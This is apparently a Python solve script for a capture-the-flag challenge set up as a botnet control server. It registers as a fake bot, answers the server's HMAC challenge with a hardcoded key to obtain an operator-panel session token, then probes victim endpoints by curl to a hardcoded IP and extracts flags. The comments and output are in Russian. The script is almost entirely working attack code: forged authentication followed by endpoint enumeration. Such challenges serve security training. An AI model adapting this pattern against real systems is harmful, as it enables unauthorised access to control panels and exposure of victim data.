#!/usr/bin/env python3
import hashlib, hmac, json, re, subprocess, time
C = 'http://89.108.116.126:8104'
UA = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/120.0.0.0'
KEY = bytes.fromhex('584453851f29430a4b3310a1287c59549e37d4ceb305a50b685515d2ef62bc10')
FLAG = re.compile(r'CTF365\{[^}]{1,200}\}')

def req(method, path, obj=None, form=None, token=None):
    cmd = ['curl','-sS','--compressed','-m','20','-A',UA,'-X',method,C+path,'-H','Accept: application/json,*/*']
    if token: cmd += ['-H','Authorization: Bearer '+token]
    if obj is not None: cmd += ['-H','Content-Type: application/json','-d',json.dumps(obj)]
    if form is not None: cmd += ['-H','Content-Type: application/x-www-form-urlencoded','--data',form]
    return subprocess.run(cmd, capture_output=True, text=True, errors='replace').stdout

reg = json.loads(req('POST','/api/register',{'bot_id':'tb01'}))
ch = reg['challenge']
auth = json.loads(req('POST','/api/auth',{'bot_id':'tb01','challenge':ch,
        'response': hmac.new(KEY, bytes.fromhex(ch), hashlib.sha256).hexdigest()}))
panel, tok = auth['operator_panel'], auth['session_token']
for v in ['TRUSTUS-WKS-MGR02', 'trustus-wks-mgr02', 'mgr02', 'victim', 'list', 'all']:
    o = req('GET', panel + '/victim/' + v, token=tok)
    hits = FLAG.findall(o)
    print(f'victim/{v}: длина {len(o)} флаги={hits}')
    if hits:
        for h in hits: print('!!! ФЛАГ:', h)
    time.sleep(0.3)
o = req('GET', panel, token=tok)
print('panel root длина', len(o), 'флаги', FLAG.findall(o))
# ссылки на других жертв внутри панели
for m in sorted(set(re.findall(r'/victim/([A-Za-z0-9_\-]+)', o))):
    print('  victim в ссылках:', m)
